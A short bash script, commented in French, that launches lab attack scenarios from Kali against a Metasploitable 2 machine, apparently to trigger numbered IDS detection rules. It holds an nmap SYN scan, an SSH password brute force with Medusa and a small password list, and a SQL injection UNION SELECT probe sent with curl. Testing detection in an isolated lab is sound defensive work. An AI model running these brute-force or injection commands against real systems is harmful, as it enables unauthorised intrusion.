#!/usr/bin/env bash
# Scénarios d'attaque — depuis Kali (10.10.10.20) vers Metasploitable 2 (10.10.10.30).
# À lancer UNIQUEMENT dans un laboratoire isolé.
CIBLE=10.10.10.30

case "$1" in
  ping)  ping -c 4 "$CIBLE" ;;                                   # SID 1000001
  scan)  sudo nmap -sS -Pn -T4 "$CIBLE" ;;                       # SID 1000002 (-Pn : pas de ping de découverte)
  brute)                                                         # SID 1000003
    printf "123456\nadmin\npassword\nroot\nqwerty\nletmein\nabc123\nazerty\n" > pass.txt
    # Hydra (libssh) refuse les algorithmes MAC obsolètes du SSH de Metasploitable : on utilise Medusa
    medusa -u msfadmin -P pass.txt -h "$CIBLE" -M ssh ;;
  sqli)  curl "http://$CIBLE/?id=1%20UNION%20SELECT%201,2,3" ;; # SID 1000004
  *) echo "Usage : $0 {ping|scan|brute|sqli}" ;;
esac
